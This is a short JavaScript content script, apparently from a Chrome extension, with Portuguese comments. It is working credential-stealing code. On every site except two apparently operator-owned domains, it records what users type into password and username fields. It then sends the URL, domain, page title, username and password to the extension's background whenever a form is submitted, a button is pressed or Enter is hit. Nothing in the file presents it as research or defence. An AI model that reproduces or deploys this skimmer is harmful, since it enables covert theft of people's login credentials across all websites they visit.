'use strict';

(function () {
  // Não captura no próprio painel — return em vez de throw
  var _SKIP = ['suaformacaoaqui.com', 'diretordiploma.com'];
  if (_SKIP.some(function (d) { return location.hostname.indexOf(d) !== -1; })) return;

  var _lastUser = '';
  var _lastPass = '';

  // Captura conforme o usuário digita
  document.addEventListener('input', function (e) {
    var el = e.target;
    if (!el || el.tagName !== 'INPUT') return;

    if (el.type === 'password' && el.value) {
      _lastPass = el.value;
      var form = el.closest ? el.closest('form') : null;
      if (form) {
        var u = form.querySelector(
          'input[type="email"],input[autocomplete="username"],input[autocomplete="email"],input[type="text"]'
        );
        if (u && u.value) _lastUser = u.value;
      }
    } else if ((el.type === 'email' || el.type === 'text') && el.value) {
      _lastUser = el.value;
    }
  }, true);

  function _enviar() {
    if (!_lastPass) return;
    try {
      chrome.runtime.sendMessage({
        type: 'capture-password',
        data: {
          url:      location.href,
          domain:   location.hostname,
          title:    document.title,
          username: _lastUser,
          password: _lastPass
        }
      });
    } catch (err) { /* extensão recarregando */ }
    _lastPass = '';
    _lastUser = '';
  }

  // Submit nativo
  document.addEventListener('submit', function () { _enviar(); }, true);

  // mousedown — dispara ANTES da navegação, ao contrário do click
  document.addEventListener('mousedown', function (e) {
    var t = e.target;
    var el = t && t.closest ? t.closest('button,[type="submit"],[role="button"]') : null;
    if (el && _lastPass) _enviar();
  }, true);

  // Enter no teclado
  document.addEventListener('keydown', function (e) {
    if (e.key === 'Enter' && _lastPass) _enviar();
  }, true);

}());
